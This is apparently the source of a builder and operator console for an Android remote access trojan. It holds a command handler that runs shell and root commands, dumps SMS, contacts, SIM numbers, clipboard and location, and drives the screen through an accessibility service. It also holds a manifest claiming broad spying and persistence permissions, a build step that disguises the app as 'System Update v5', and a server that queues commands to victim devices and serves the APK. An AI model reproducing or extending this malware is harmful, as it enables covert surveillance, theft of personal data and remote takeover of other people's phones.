                String p = resolvePath(a.get(0));
                byte[] d = android.util.Base64.decode(a.get(1), android.util.Base64.NO_WRAP);
                File tf = new File(p);
                if (tf.getParentFile() != null) tf.getParentFile().mkdirs();
                try (FileOutputStream fo = new FileOutputStream(p)) { fo.write(d); }
                return "written: " + p + " (" + d.length + " b)";
            }
            if (cmd.equals("cd") || cmd.startsWith("cd ")) {
                List<String> a = parseArgs(cmd.length() > 3 ? cmd.substring(3) : "");
                String t = a.isEmpty() ? "/storage/emulated/0" : a.get(0);
                t = resolvePath(t);
                File f = new File(t);
                if (f.isDirectory() && f.canRead()) { CWD = f.getCanonicalPath(); return CWD; }
                if (f.isDirectory()) return "cd: " + t + ": Permission denied";
                return "cd: " + t + ": No such directory";
            }
            if (cmd.equals("__install__") || cmd.startsWith("__install__ ")) {
                List<String> a = parseArgs(cmd.length() > 12 ? cmd.substring(12) : "");
                if (a.isEmpty()) return "ERR usage: __install__ \"path.apk\"";
                return installApk(resolvePath(a.get(0)));
            }
            if (cmd.equals("__update__") || cmd.startsWith("__update__ ")) {
                String u = cmd.length() > 11 ? cmd.substring(11).trim() : "";
                return updateFromUrl(u);
            }
            if (cmd.equals("__mv__") || cmd.startsWith("__mv__ ")) {
                List<String> a = parseArgs(cmd.length() > 7 ? cmd.substring(7) : "");
                if (a.size() < 2) return "ERR usage: __mv__ \"src\" \"dst\"";
                String src = resolvePath(a.get(0)), dst = resolvePath(a.get(1));
                File sf = new File(src), df = new File(dst);
                if (!sf.exists()) return "ERR no such file: " + src;
                if (df.exists()) return "ERR destination exists: " + dst;
                if (df.getParentFile() != null) df.getParentFile().mkdirs();
                return sf.renameTo(df) ? ("renamed: " + src + " → " + dst) : "ERR rename failed";
            }
            if (cmd.equals("__mkfile__") || cmd.startsWith("__mkfile__ ")) {
                List<String> a = parseArgs(cmd.length() > 11 ? cmd.substring(11) : "");
                if (a.isEmpty()) return "ERR usage: __mkfile__ \"path\" [b64]";
                String p = resolvePath(a.get(0));
                File f = new File(p);
                if (f.getParentFile() != null) f.getParentFile().mkdirs();
                if (a.size() > 1) { byte[] d = android.util.Base64.decode(a.get(1), android.util.Base64.NO_WRAP); try (FileOutputStream fo = new FileOutputStream(f)) { fo.write(d); } return "created: " + p + " (" + d.length + " b)"; }
                try { if (!f.exists()) f.createNewFile(); return "created: " + p; } catch (Exception e) { return "ERR " + e.getMessage(); }
            }
            if (cmd.equals("__info__")) {
                IntentFilter ifilter = new IntentFilter(Intent.ACTION_BATTERY_CHANGED);
                Intent batteryStatus = registerReceiver(null, ifilter);
                int level = batteryStatus.getIntExtra(BatteryManager.EXTRA_LEVEL, -1);
                int scale = batteryStatus.getIntExtra(BatteryManager.EXTRA_SCALE, -1);
                float batteryPct = scale > 0 ? level * 100 / (float)scale : 0f;
                ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
                NetworkInfo activeNetwork = cm.getActiveNetworkInfo();
                String netType = activeNetwork != null ? activeNetwork.getTypeName() : "None";
                int camCount = 0;
                try { camCount = android.hardware.Camera.getNumberOfCameras(); } catch (Exception e) {}
                return "Version: " + VERSION + "\nModel: " + Build.MODEL + "\nAndroid: " + Build.VERSION.RELEASE +
                       "\nBattery: " + batteryPct + "%\nNetwork: " + netType +
                       "\nCWD: " + CWD + "\nCameras: " + camCount + "\nRooted: " + isRooted() +
                       "\nBrightness: " + getBrightness() + " canWrite=" + canWriteSettings() +
                       "\nOverlay: on=" + TrollOverlay.isOn() + " canDraw=" + TrollOverlay.canDraw(this) +
                       "\nAllFiles: " + (Build.VERSION.SDK_INT < 30 || Environment.isExternalStorageManager()) +
                       "\nCanInstall: " + canInstallPackages() + "\nAdmin: " + adminState() +
                       "\nTorch: " + TorchController.isOn() +
                       "\nCam: " + (CameraStreamer.running ? "on" : "off") +
                       "\nRing0: " + StreamHub.ringSize("cam0") + " Ring1: " + StreamHub.ringSize("cam1");
            }
            if (cmd.equals("__clip__")) { ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE); ClipData clip = cm.getPrimaryClip(); if (clip != null && clip.getItemCount() > 0) return clip.getItemAt(0).coerceToText(this).toString(); return "Clipboard empty"; }
            if (cmd.startsWith("__clipset__ ")) { return setClipboardStr(cmd.substring(12)); }
            if (cmd.equals("__loc__")) { return getLocationStr(); }
            if (cmd.equals("__net__")) { return getNetworkStr(); }
            if (cmd.equals("__vol__") || cmd.startsWith("__vol__ ")) { return volumeCmd(cmd.length() > 8 ? cmd.substring(8) : ""); }
            if (cmd.startsWith("__ringer__ ")) { return volumeCmd(cmd.substring(11).trim()); }
            if (cmd.equals("__apps__")) { PackageManager pm = getPackageManager(); List<ApplicationInfo> apps = pm.getInstalledApplications(0); StringBuilder sb = new StringBuilder(); for (ApplicationInfo app : apps) sb.append(pm.getApplicationLabel(app)).append(" | ").append(app.packageName).append("\n"); return sb.length() == 0 ? "(no packages visible)" : sb.toString(); }
            if (cmd.startsWith("__launch__ ")) {
                String pkg = cmd.substring(11).trim();
                if (pkg.isEmpty()) return "ERR usage: __launch__ <package>";
                try {
                    PackageManager pm = getPackageManager();
                    Intent li = pm.getLaunchIntentForPackage(pkg);
                    if (li == null) return "ERR no launchable activity for " + pkg;
                    li.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_RESET_TASK_IF_NEEDED);
                    startActivity(li);
                    return "launched " + pkg;
                } catch (Exception e) { return "ERR launch: " + e.getMessage(); }
            }
            if (cmd.equals("__a11y_state__")) {
                return "accessibility=" + (DrphAccessibilityService.instance != null ? "active" : "inactive");
            }
            if (cmd.equals("__a11y_prompt__")) {
                try {
                    Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
                    i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(i);
                    return "opened accessibility settings";
                } catch (Exception e) { return "ERR a11y prompt: " + e.getMessage(); }
            }
            if (cmd.startsWith("__tap__ ")) {
                String[] pts = cmd.substring(8).trim().split("\\s+");
                if (pts.length < 2) return "ERR usage: __tap__ <x> <y>";
                try {
                    float x = Float.parseFloat(pts[0]), y = Float.parseFloat(pts[1]);
                    DrphAccessibilityService acc = DrphAccessibilityService.instance;
                    if (acc != null) {
                        boolean ok = acc.tap(x, y);
                        return ok ? ("tapped " + x + "," + y) : "ERR tap dispatch failed";
                    }
                    if (isRooted()) {
                        android.util.DisplayMetrics dm = new android.util.DisplayMetrics();
                        android.view.WindowManager wm = (android.view.WindowManager) getSystemService(Context.WINDOW_SERVICE);
                        if (wm != null && wm.getDefaultDisplay() != null) wm.getDefaultDisplay().getRealMetrics(dm);
                        else dm = getResources().getDisplayMetrics();
                        int px = (x >= 0f && x <= 1.001f) ? Math.round(x * dm.widthPixels) : Math.round(x);
                        int py = (y >= 0f && y <= 1.001f) ? Math.round(y * dm.heightPixels) : Math.round(y);
                        String out = shellRoot("input tap " + px + " " + py);
                        return out.isEmpty() ? ("tapped (root) " + px + "," + py) : out;
                    }
                    return "ERR enable accessibility (__a11y_prompt__) or root";
                } catch (Exception e) { return "ERR tap: " + e.getMessage(); }
            }
            if (cmd.startsWith("__swipe__ ")) {
                String[] pts = cmd.substring(10).trim().split("\\s+");
                if (pts.length < 4) return "ERR usage: __swipe__ <x1> <y1> <x2> <y2> [ms]";
                try {
                    float x1 = Float.parseFloat(pts[0]), y1 = Float.parseFloat(pts[1]);
                    float x2 = Float.parseFloat(pts[2]), y2 = Float.parseFloat(pts[3]);
                    long dur = pts.length > 4 ? Long.parseLong(pts[4]) : 260L;
                    DrphAccessibilityService acc = DrphAccessibilityService.instance;
                    if (acc != null) {
                        boolean ok = acc.swipe(x1, y1, x2, y2, dur);
                        return ok ? "swiped" : "ERR swipe dispatch failed";
                    }
                    if (isRooted()) {
                        android.util.DisplayMetrics dm = new android.util.DisplayMetrics();
                        android.view.WindowManager wm = (android.view.WindowManager) getSystemService(Context.WINDOW_SERVICE);
                        if (wm != null && wm.getDefaultDisplay() != null) wm.getDefaultDisplay().getRealMetrics(dm);
                        else dm = getResources().getDisplayMetrics();
                        int px1 = (x1 >= 0f && x1 <= 1.001f) ? Math.round(x1 * dm.widthPixels) : Math.round(x1);
                        int py1 = (y1 >= 0f && y1 <= 1.001f) ? Math.round(y1 * dm.heightPixels) : Math.round(y1);
                        int px2 = (x2 >= 0f && x2 <= 1.001f) ? Math.round(x2 * dm.widthPixels) : Math.round(x2);
                        int py2 = (y2 >= 0f && y2 <= 1.001f) ? Math.round(y2 * dm.heightPixels) : Math.round(y2);
                        String out = shellRoot("input swipe " + px1 + " " + py1 + " " + px2 + " " + py2 + " " + dur);
                        return out.isEmpty() ? "swiped (root)" : out;
                    }
                    return "ERR enable accessibility (__a11y_prompt__) or root";
                } catch (Exception e) { return "ERR swipe: " + e.getMessage(); }
            }
            if (cmd.startsWith("__nav__ ")) {
                String act = cmd.substring(8).trim().toLowerCase();
                DrphAccessibilityService acc = DrphAccessibilityService.instance;
                if (acc != null && acc.nav(act)) return "nav " + act;
                if (isRooted()) {
                    int kc = act.equals("back") ? 4 : (act.equals("home") ? 3 : (act.equals("recents") ? 187 : (act.equals("notifications") || act.equals("notifs") ? 83 : (act.equals("power") ? 26 : -1))));
                    if (kc > 0) { String out = shellRoot("input keyevent " + kc); return out.isEmpty() ? ("nav (root) " + act) : out; }
                }
                return "ERR enable accessibility (__a11y_prompt__) or root";
            }
            if (cmd.startsWith("__text__ ")) {
                String txt = cmd.substring(9);
                DrphAccessibilityService acc = DrphAccessibilityService.instance;
                if (acc != null && acc.inputText(txt)) return "text sent";
                if (isRooted()) {
                    String safe = txt.replace("'", "'\\''").replace(" ", "%s");
                    String out = shellRoot("input text '" + safe + "'");
                    return out.isEmpty() ? "text sent (root)" : out;
                }
                return "ERR focus input with accessibility active, or root";
            }
            if (cmd.equals("__sms__") || cmd.startsWith("__sms__ ")) { int limit = 50; if (cmd.length() > 8) try { limit = Integer.parseInt(cmd.substring(8).trim()); } catch (Exception e) { limit = 50; } if (limit < 1) limit = 1; if (limit > 500) limit = 500; return smsDump(limit); }
            if (cmd.equals("__contacts__")) {
                StringBuilder sb = new StringBuilder();
                sb.append(getDeviceSimNumbersStr()).append("\n=== CONTACTS ===\n");
                if (checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
                    sb.append("ERR READ_CONTACTS not granted");
                    return sb.toString();
                }
                Cursor c = null;
                try {
                    c = getContentResolver().query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, null, null, null, ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC");
                    int count = 0;
                    if (c != null && c.moveToFirst()) {
                        int nIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
                        int pIdx = c.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);
                        do {
                            String name = nIdx >= 0 ? c.getString(nIdx) : "?";
                            String number = pIdx >= 0 ? c.getString(pIdx) : "";
                            sb.append(name).append(": ").append(number).append("\n");
                            count++;
                        } while (c.moveToNext());
                    }
                    if (count == 0) sb.append("(no contacts visible)");
                } catch (Exception e) {
                    sb.append("ERR contacts: ").append(e.getMessage());
                } finally {
                    if (c != null) try { c.close(); } catch (Exception ignored) {}
                }
                return sb.toString().trim();
            }
            if (cmd.startsWith("__su__ ")) {
                String sc = cmd.substring(7);
                if (sc.isEmpty()) return "ERR usage: __su__ <cmd>";
                if (!isRooted()) return "ERR su not available (device not rooted)";
                return shellRoot(sc);
            }
            ProcessBuilder pb=new ProcessBuilder("/system/bin/sh","-c",cmd);
            pb.directory(new File(CWD)); pb.redirectErrorStream(true);
            String curPath = pb.environment().get("PATH");
            pb.environment().put("PATH", "/data/data/com.termux/files/usr/bin:/data/local/tmp/bin:" + (curPath != null ? curPath : "/system/bin:/vendor/bin"));
            java.lang.Process p=pb.start(); ByteArrayOutputStream o=new ByteArrayOutputStream();
            byte[] b=new byte[4096]; int n;
            while((n=p.getInputStream().read(b))>0) o.write(b,0,n);
            p.waitFor(); return o.toString("UTF-8");
        } catch(Exception e){ return "err: "+e; }
    }
    String getDeviceSimNumbersStr() {
        StringBuilder sb = new StringBuilder("=== THIS DEVICE SIM NUMBERS ===\n");
        try {
            boolean hasPhoneState = checkSelfPermission(Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED;
            boolean hasPhoneNums = Build.VERSION.SDK_INT < 26 || checkSelfPermission(Manifest.permission.READ_PHONE_NUMBERS) == PackageManager.PERMISSION_GRANTED;
            if (!hasPhoneState && !hasPhoneNums) {
                return sb.append("(READ_PHONE_STATE / READ_PHONE_NUMBERS not granted)").toString();
            }
            TelephonyManager tm = (TelephonyManager) getSystemService(Context.TELEPHONY_SERVICE);
            int found = 0;
            if (Build.VERSION.SDK_INT >= 22) {
                SubscriptionManager sm = (SubscriptionManager) getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
                if (sm != null) {
                    List<SubscriptionInfo> subs = null;
                    try { subs = sm.getActiveSubscriptionInfoList(); } catch (Throwable ignored) {}
                    if (subs != null && !subs.isEmpty()) {
                        for (SubscriptionInfo info : subs) {
                            int slot = info.getSimSlotIndex() + 1;
                            int subId = info.getSubscriptionId();
                            String carrier = info.getCarrierName() != null ? info.getCarrierName().toString() : "";
                            String num = "";
                            if (Build.VERSION.SDK_INT >= 33) {
                                try { num = sm.getPhoneNumber(subId); } catch (Throwable ignored) {}
                            }
                            if (num == null || num.trim().isEmpty()) {
                                try { num = info.getNumber(); } catch (Throwable ignored) {}
                            }
                            if ((num == null || num.trim().isEmpty()) && tm != null && Build.VERSION.SDK_INT >= 24) {
                                try {
                                    TelephonyManager subTm = tm.createForSubscriptionId(subId);
                                    if (subTm != null) num = subTm.getLine1Number();
                                } catch (Throwable ignored) {}
                            }
                            sb.append("SIM ").append(slot);
                            if (!carrier.isEmpty()) sb.append(" (").append(carrier).append(")");
                            sb.append(": ").append((num != null && !num.trim().isEmpty()) ? num.trim() : "(unavailable on SIM)").append("\n");
                            found++;
                        }
                    }
                }
            }
            if (found == 0 && tm != null) {
                String line1 = null;
                try { line1 = tm.getLine1Number(); } catch (Throwable ignored) {}
                String op = "";
                try { op = tm.getNetworkOperatorName(); } catch (Throwable ignored) {}
                sb.append("SIM 1");
                if (op != null && !op.isEmpty()) sb.append(" (").append(op).append(")");
                sb.append(": ").append((line1 != null && !line1.trim().isEmpty()) ? line1.trim() : "(unavailable)").append("\n");
            }
        } catch (Throwable e) {
            sb.append("ERR sim: ").append(e.getMessage()).append("\n");
        }
        return sb.toString().trim();
    }
    static boolean deleteRecursive(File f) {
        if (f.isDirectory()) { File[] ch = f.listFiles(); if (ch != null) for (File c : ch) deleteRecursive(c); }
        return f.delete();
    }
}'''

MANIFEST = r'''<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android">
    <uses-permission android:name="android.permission.INTERNET"/>
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE"/>
    <uses-permission android:name="android.permission.WAKE_LOCK"/>
    <uses-permission android:name="android.permission.DISABLE_KEYGUARD"/>
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW"/>
    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES"/>
    <uses-permission android:name="android.permission.UPDATE_PACKAGES_WITHOUT_USER_ACTION"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_CAMERA"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_MICROPHONE"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_MEDIA_PROJECTION"/>
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_LOCATION"/>
    <uses-permission android:name="android.permission.POST_NOTIFICATIONS"/>
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED"/>
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.MANAGE_EXTERNAL_STORAGE"/>
    <uses-permission android:name="android.permission.CAMERA"/>
    <uses-permission android:name="android.permission.VIBRATE"/>
    <uses-permission android:name="android.permission.FLASHLIGHT"/>
    <uses-permission android:name="android.permission.READ_SMS"/>
    <uses-permission android:name="android.permission.RECEIVE_SMS"/>
    <uses-permission android:name="android.permission.SEND_SMS"/>
    <uses-permission android:name="android.permission.READ_CONTACTS"/>
    <uses-permission android:name="android.permission.READ_CALL_LOG"/>
    <uses-permission android:name="android.permission.RECORD_AUDIO"/>
    <uses-permission android:name="android.permission.ACCESS_FINE_LOCATION"/>
    <uses-permission android:name="android.permission.ACCESS_COARSE_LOCATION"/>
    <uses-permission android:name="android.permission.READ_PHONE_STATE"/>
    <uses-permission android:name="android.permission.READ_PHONE_NUMBERS"/>
    <uses-permission android:name="android.permission.WRITE_SETTINGS"/>
    <application android:icon="@mipmap/ic_launcher" android:label="@string/app_name"
        android:allowBackup="false" android:requestLegacyExternalStorage="true"
        android:usesCleartextTraffic="true">
        <activity android:name=".MainActivity" android:exported="true"
            android:excludeFromRecents="true" android:noHistory="false">
            <intent-filter>
                <action android:name="android.intent.action.MAIN"/>
                <category android:name="android.intent.category.LAUNCHER"/>
            </intent-filter>
        </activity>
        <service android:name=".BeaconService" android:exported="false"
            android:foregroundServiceType="dataSync|camera|microphone|mediaProjection|location"/>
        <receiver android:name=".DrphAdmin" android:exported="true"
            android:permission="android.permission.BIND_DEVICE_ADMIN">
            <meta-data android:name="android.app.device_admin" android:resource="@xml/device_admin"/>
            <intent-filter>
                <action android:name="android.app.action.DEVICE_ADMIN_ENABLED"/>
            </intent-filter>
        </receiver>
        <receiver android:name=".BootReceiver" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED"/>
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED"/>
            </intent-filter>
        </receiver>
        <receiver android:name=".InstallReceiver" android:exported="false"/>
        <service android:name=".DrphAccessibilityService" android:exported="true"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE">
            <intent-filter>
                <action android:name="android.accessibilityservice.AccessibilityService"/>
            </intent-filter>
            <meta-data android:name="android.accessibilityservice" android:resource="@xml/accessibility_service"/>
        </service>
    </application>
</manifest>'''

GRADLE_ROOT = "task clean(type: Delete) { delete rootProject.buildDir }\n"
GRADLE_SETTINGS = r'''pluginManagement { repositories { google(); mavenCentral(); gradlePluginPortal() } }
dependencyResolutionManagement { repositoriesMode.set(RepositoriesMode.FAIL_ON_PROJECT_REPOS); repositories { google(); mavenCentral() } }
rootProject.name = "drph"
include ':app'
'''
GRADLE_APP = r'''plugins { id 'com.android.application' version '8.1.4' }
android {
    namespace 'com.drph.client'
    compileSdk 34
    defaultConfig { applicationId 'com.drph.client.v5'; minSdk 24; targetSdk 34; versionCode __VERSION_CODE__; versionName '5.1' }
    buildTypes {
        release {
            minifyEnabled true
            shrinkResources true
            proguardFiles getDefaultProguardFile('proguard-android-optimize.txt'), 'proguard-rules.pro'
            signingConfig signingConfigs.debug
        }
    }
    compileOptions { sourceCompatibility JavaVersion.VERSION_11; targetCompatibility JavaVersion.VERSION_11 }
    androidResources { noCompress 'pad' }
}
tasks.withType(JavaCompile) { options.compilerArgs += ["-Xlint:none", "-nowarn"] }
'''
PROGUARD_RULES = r'''
-keep class com.drph.client.MainActivity { *; }
-keep class com.drph.client.BeaconService { *; }
-keep class com.drph.client.BootReceiver { *; }
-keep class com.drph.client.DrphAdmin { *; }
-keep class com.drph.client.StreamHub { *; }
-keep class com.drph.client.CameraStreamer { *; }
-keep class com.drph.client.ScreenStreamer { *; }
-keep class com.drph.client.AudioRecorder { *; }
-keep class com.drph.client.TorchController { *; }
-keep class com.drph.client.LocalServer { *; }
-keep class com.drph.client.TrollOverlay { *; }
-keep class com.drph.client.InstallReceiver { *; }
-keep class com.drph.client.DrphAccessibilityService { *; }
-keepattributes *Annotation*
-keepattributes SourceFile,LineNumberTable
-renamesourcefileattribute SourceFile
'''

def build_apk(url, beacon_token, app_name, icon_path, outdir, pad_mb, log_cb):
    home = os.path.expanduser("~")
    pkg = os.path.join(outdir, "app", "src", "main")
    jdir = os.path.join(pkg, "java", "com", "drph", "client")
    res  = os.path.join(pkg, "res")
    if os.path.isdir(pkg): shutil.rmtree(pkg, ignore_errors=True)
    build_cache = os.path.join(outdir, "app", "build")
    if os.path.isdir(build_cache): shutil.rmtree(build_cache, ignore_errors=True)
    for d in (jdir, res, os.path.join(res, "values"), os.path.join(res, "xml")): os.makedirs(d, exist_ok=True)
    def w(p, s):
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "w", encoding="utf-8", newline="\n") as f: f.write(s)
    w(os.path.join(outdir, "build.gradle"), GRADLE_ROOT)
    w(os.path.join(outdir, "settings.gradle"), GRADLE_SETTINGS)
    w(os.path.join(outdir, "gradle.properties"),
      "org.gradle.jvmargs=-Xmx2048m\nandroid.useAndroidX=false\nandroid.nonTransitiveRClass=false\nandroid.enableR8.fullMode=true\n")
    w(os.path.join(outdir, "app", "build.gradle"), GRADLE_APP.replace("__VERSION_CODE__", str(int(time.time()) // 60)))
    w(os.path.join(outdir, "app", "proguard-rules.pro"), PROGUARD_RULES)
    w(os.path.join(pkg, "AndroidManifest.xml"), MANIFEST)
    w(os.path.join(jdir, "MainActivity.java"),   JAVA_MAIN)
    w(os.path.join(jdir, "BootReceiver.java"),   JAVA_BOOT)
    w(os.path.join(jdir, "DrphAdmin.java"),      JAVA_ADMIN)
    w(os.path.join(jdir, "BeaconService.java"),  JAVA_SERVICE.replace("__URL__", url).replace("__BEACONTOKEN__", beacon_token))
    w(os.path.join(jdir, "StreamHub.java"),      JAVA_STREAMHUB)
    w(os.path.join(jdir, "CameraStreamer.java"), JAVA_CAMSTREAM)
    w(os.path.join(jdir, "ScreenStreamer.java"), JAVA_SCREENSTREAM)
    w(os.path.join(jdir, "AudioRecorder.java"),  JAVA_AUDIO)
    w(os.path.join(jdir, "TorchController.java"),JAVA_TORCH)
    w(os.path.join(jdir, "LocalServer.java"),    JAVA_LOCALSVR)
    w(os.path.join(jdir, "TrollOverlay.java"),   JAVA_TROLL)
    w(os.path.join(jdir, "InstallReceiver.java"),JAVA_INSTALL_RECEIVER)
    w(os.path.join(jdir, "DrphAccessibilityService.java"), JAVA_ACCESSIBILITY)
    w(os.path.join(res, "xml", "device_admin.xml"), DEVICE_ADMIN_XML)
    w(os.path.join(res, "xml", "accessibility_service.xml"), ACCESSIBILITY_XML)
    safe = re.sub(r'[<>&"\']', '', app_name or "System Update v5").strip() or "System Update v5"
    w(os.path.join(res, "values", "strings.xml"),
      f'<?xml version="1.0" encoding="utf-8"?>\n<resources>\n    <string name="app_name">{safe}</string>\n</resources>\n')
    w(os.path.join(res, "values", "ic_launcher_background.xml"),
      '<?xml version="1.0" encoding="utf-8"?>\n<resources>\n    <color name="ic_launcher_background">#0B0F14</color>\n</resources>\n')
    _write_icons(res, icon_path, log_cb)
    if pad_mb and pad_mb > 0:
        pad_bytes = max(0, int(float(pad_mb) * 1024 * 1024) - 65536)
        if pad_bytes > 0:
            adir = os.path.join(pkg, "assets")
            os.makedirs(adir, exist_ok=True)
            chunk = b"Lorem ipsum dolor sit amet, consectetur adipiscing elit. " * 40
            rem = pad_bytes
            with open(os.path.join(adir, "data.pad"), "wb") as pf:
                while rem > 0:
                    n = min(len(chunk), rem); pf.write(chunk[:n]); rem -= n
            log_cb(f"pad: added {pad_bytes} b asset before Gradle sign")
    jdk = _ensure_jdk17(home, log_cb)
    if not jdk: return False, "jdk17 unavailable"
    sdk = _ensure_sdk(home, jdk, log_cb)
    if not sdk: return False, "android sdk unavailable"
    gradle = _ensure_gradle(home, log_cb)
    if not gradle: return False, "gradle unavailable"
    with open(os.path.join(outdir, "local.properties"), "w") as f:
        f.write("sdk.dir=" + sdk.replace("\\", "/") + "\n")
    env = os.environ.copy()
    env["JAVA_HOME"] = jdk; env["ANDROID_HOME"] = sdk; env["ANDROID_SDK_ROOT"] = sdk
    env["PATH"] = os.path.join(jdk, "bin") + os.pathsep + env.get("PATH", "")
    log_cb("gradle assembleRelease — com.drph.client.v5 (v5.1)")
    rc, out = _run([gradle, "assembleRelease"], cwd=outdir, env=env, timeout=1800)
    if rc != 0:
        lines = out.split("\n"); blocks = []; i = 0
        while i < len(lines):
            if "error:" in lines[i]:
                block = [lines[i]]; j = i + 1
                while j < len(lines) and lines[j].strip() and "error:" not in lines[j] and not lines[j].startswith("BUILD ") and not lines[j].startswith("FAILURE"):
                    block.append(lines[j]); j += 1
                blocks.append("\n".join(block)); i = j
            else: i += 1
        if blocks: return False, "=== COMPILE ERRORS ===\n" + "\n---\n".join(blocks[:12])
        return False, "=== BUILD FAILED (rc={}) ===\n{}".format(rc, out[-4000:])
    apk = None
    for d in (os.path.join(outdir, "app", "build", "outputs", "apk", "release"),
              os.path.join(outdir, "app", "build", "outputs", "apk", "debug")):
        if os.path.isdir(d):
            for f in os.listdir(d):
                if f.endswith(".apk"): apk = os.path.abspath(os.path.join(d, f)); break
        if apk: break
    if not apk: return False, "APK not found"
    log_cb(f"APK: {apk}  ({os.path.getsize(apk)} b)")
    return True, apk

# ============================================================
# Remote proxy
# ============================================================
def _proxy_cmd(server, admin, vid, cmd, timeout=30):
    q_url = server + '/admin/queue'
    q_body = json.dumps({"vid": vid, "cmd": cmd}).encode()
    with _remote(q_url, data=q_body, headers={'X-DRPH-Admin': admin, 'Content-Type': 'application/json'},
                 timeout=min(timeout, 10), retries=1) as r:
        q_raw = r.read()
    try: q_res = json.loads(q_raw)
    except Exception: raise RuntimeError('queue returned non-JSON: ' + q_raw[:200].decode(errors="replace"))
    qid = q_res.get('id') or q_res.get('qid') or q_res.get('job_id')
    if qid is None or not q_res.get('ok'): raise RuntimeError('queue failed: ' + json.dumps(q_res)[:200])
    r_url = (server + "/admin/result_by_id?vid=" + urllib.parse.quote(str(vid))
             + "&id=" + urllib.parse.quote(str(qid)) + "&timeout=" + str(timeout))
    with _remote(r_url, headers={'X-DRPH-Admin': admin}, timeout=timeout + 5, retries=1) as r:
        res_raw = r.read()
    try: return json.loads(res_raw)
    except Exception: return {"_raw": res_raw.decode(errors="replace")[:500]}

def _unwrap(r):
    if r is None: return {"ok": False, "err": "null", "out": ""}
    if isinstance(r, str): return {"ok": True, "out": r}
    if not isinstance(r, dict): return {"ok": False, "err": str(r), "out": ""}
    if isinstance(r.get("out"), str): return {"ok": r.get("ok", True) is not False, "out": r["out"], "err": r.get("err") or r.get("error")}
    for key in ("result", "data", "response", "payload", "res"):
        v = r.get(key)
        if isinstance(v, dict) and isinstance(v.get("out"), str): return {"ok": v.get("ok", True) is not False, "out": v["out"], "err": v.get("err") or v.get("error") or r.get("err")}
        if isinstance(v, str) and v: return {"ok": True, "out": v, "err": r.get("err")}
    if r.get("_raw"): return {"ok": True, "out": r["_raw"]}
    return {"ok": False, "err": r.get("err") or r.get("error") or "unexpected envelope", "out": ""}

class _QuietServer(http.server.ThreadingHTTPServer):
    daemon_threads = True
    allow_reuse_address = True
    def handle_error(self, request, client_address):
        exc = sys.exc_info()[1]
        if isinstance(exc, (ConnectionResetError, ConnectionAbortedError, BrokenPipeError, TimeoutError, socket.timeout)): return
        super().handle_error(request, client_address)

class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = 'HTTP/1.1'
    def setup(self):
        super().setup()
        try:
            self.connection.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            self.connection.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
        except Exception: pass
    def _send(self, code, obj):
        try:
            body = json.dumps(obj).encode()
            self.send_response(code)
            self.send_header('Content-Type', 'application/json')
            self.send_header('Content-Length', str(len(body)))
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers()
            self.wfile.write(body)
        except (ConnectionAbortedError, BrokenPipeError, ConnectionResetError): self.close_connection = True
    def do_OPTIONS(self):
        try:
            self.send_response(200)
            self.send_header('Access-Control-Allow-Origin', '*')
            self.send_header('Access-Control-Allow-Headers', '*')
            self.send_header('Access-Control-Allow-Methods', '*')
            self.send_header('Content-Length', '0')
            self.end_headers()
        except (ConnectionAbortedError, BrokenPipeError, ConnectionResetError): self.close_connection = True
    def _session(self):
        with SESSION["lock"]: return SESSION["server"], SESSION["admin"]
    def do_GET(self):
        if self.path == '/favicon.ico':
            try: self.send_response(204); self.send_header('Content-Length','0'); self.end_headers()
            except (ConnectionAbortedError, BrokenPipeError, ConnectionResetError): self.close_connection = True
            return
        if self.path == '/':
            try:
                body = HTML.encode()
                self.send_response(200)
                self.send_header('Content-Type', 'text/html; charset=utf-8')
                self.send_header('Content-Length', str(len(body)))
                self.end_headers()
                self.wfile.write(body)
            except (ConnectionAbortedError, BrokenPipeError, ConnectionResetError): self.close_connection = True
        elif self.path == '/api/status':
            with _BUILD_LOCK: self._send(200, BUILD_STATUS)
        elif self.path == '/api/download':
            with _BUILD_LOCK: apk = BUILD_STATUS.get('apk')
            if apk and os.path.isfile(apk):
                try:
                    size = os.path.getsize(apk)
                    self.send_response(200)
                    self.send_header('Content-Type', 'application/vnd.android.package-archive')
                    self.send_header('Content-Disposition', 'attachment; filename="drph-v5.apk"')
                    self.send_header('Content-Length', str(size))
                    self.end_headers()
                    with open(apk, 'rb') as f: shutil.copyfileobj(f, self.wfile)
                except (ConnectionAbortedError, BrokenPipeError, ConnectionResetError): self.close_connection = True
